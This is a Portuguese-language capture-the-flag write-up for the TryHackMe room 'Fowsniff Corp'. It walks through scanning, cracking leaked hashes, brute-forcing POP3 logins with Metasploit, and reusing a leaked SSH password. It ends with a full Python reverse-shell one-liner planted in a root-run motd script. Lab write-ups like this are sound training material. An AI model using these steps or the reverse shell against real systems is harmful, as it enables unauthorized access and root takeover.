# Fowsniff Corp — TryHackMe

- **Plataforma:** TryHackMe
- **Link:** https://tryhackme.com/r/room/ctf
- **Objetivo:** Obter acesso inicial e escalar privilégios até `root`.
- **Data estimada:** Abril/2024

---

## 1. Reconhecimento e Varredura

Inicialmente, executei o `nmap` para listar as portas abertas:

```bash
nmap -v -sSV -p- -Pn -T5 <IP_DA_MAQUINA>
```

Portas encontradas:

```text
22/tcp   SSH
80/tcp   HTTP
110/tcp  POP3
143/tcp  IMAP
```

## 2. Enumeração Web e Quebra de Hashes

Acessando a porta `80`, encontrei uma mensagem indicando que a empresa já havia sido comprometida, com um vazamento contendo usuários e hashes de senha.

Utilizei o site [hashes.com](https://hashes.com/en/decrypt/hash) para quebrar os hashes obtidos.

## 3. Enumeração POP3 (Metasploit)

Com os usuários e senhas separados em arquivos, utilizei o módulo `pop3_login` do Metasploit para identificar uma combinação válida:

```text
use auxiliary/scanner/pop3/pop3_login
set RPORT 110
set RHOSTS <IP_DA_MAQUINA>
set USER_FILE /path/to/usernames.txt
set PASS_FILE /path/to/passwords.txt
run
```

Em seguida, conectei ao POP3 via `netcat`:

```bash
nc <IP_DA_MAQUINA> 110
```

Após autenticar, li dois e-mails relevantes:

1. **De `stone@fowsniff` para todos:** avisava sobre o incidente de segurança e informava a senha temporária de SSH:

   ```text
   S1ck3nBluff+secureshell
   ```

2. **De `baksteen@fowsniff` para `seina@fowsniff`:** indicava que `baksteen` (Skyler) estava saindo mais cedo e não havia lido o e-mail de Stone — ou seja, provavelmente ainda não havia trocado a senha temporária.

## 4. Acesso Inicial (SSH)

Acessei o servidor via SSH com o usuário `baksteen` e a senha `S1ck3nBluff+secureshell`:

```bash
ssh baksteen@<IP_DA_MAQUINA>
```

## 5. Escalação de Privilégios

Verifiquei `sudo -l`, porém o usuário não estava no arquivo `sudoers`. Então busquei arquivos executáveis pertencentes ao meu grupo:

```bash
groups
find / -type f -group <nome_do_grupo> -perm /g+x 2>/dev/null
```

<details>
<summary>Explicação do comando</summary>

- `find /`: inicia a busca na raiz do sistema.
- `-type f`: procura apenas arquivos regulares.
- `-group <nome_do_grupo>`: filtra por arquivos pertencentes ao grupo informado.
- `-perm /g+x`: verifica arquivos com permissão de execução para o grupo.
- `2>/dev/null`: descarta mensagens de erro (como *Permission denied*).

</details>

Encontrei o script `/opt/cube/cube.sh`. Seu conteúdo era o mesmo banner exibido ao entrar via SSH. Conferindo `/etc/update-motd.d/00-header`, identifiquei a chamada `sh /opt/cube/cube.sh` executada com privilégios de `root` no momento do login.

Editei `/opt/cube/cube.sh` com o `vim` e adicionei uma *reverse shell* em Python:

```bash
export RHOST="10.6.57.57"; export RPORT=8080; python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
```

Por fim, abri o *listener* na minha máquina:

```bash
nc -lvnp 8080
```

Ao abrir uma nova conexão SSH em outro terminal, o script `cube.sh` foi executado pelo `update-motd.d`, devolvendo uma shell com privilégios de `root`.
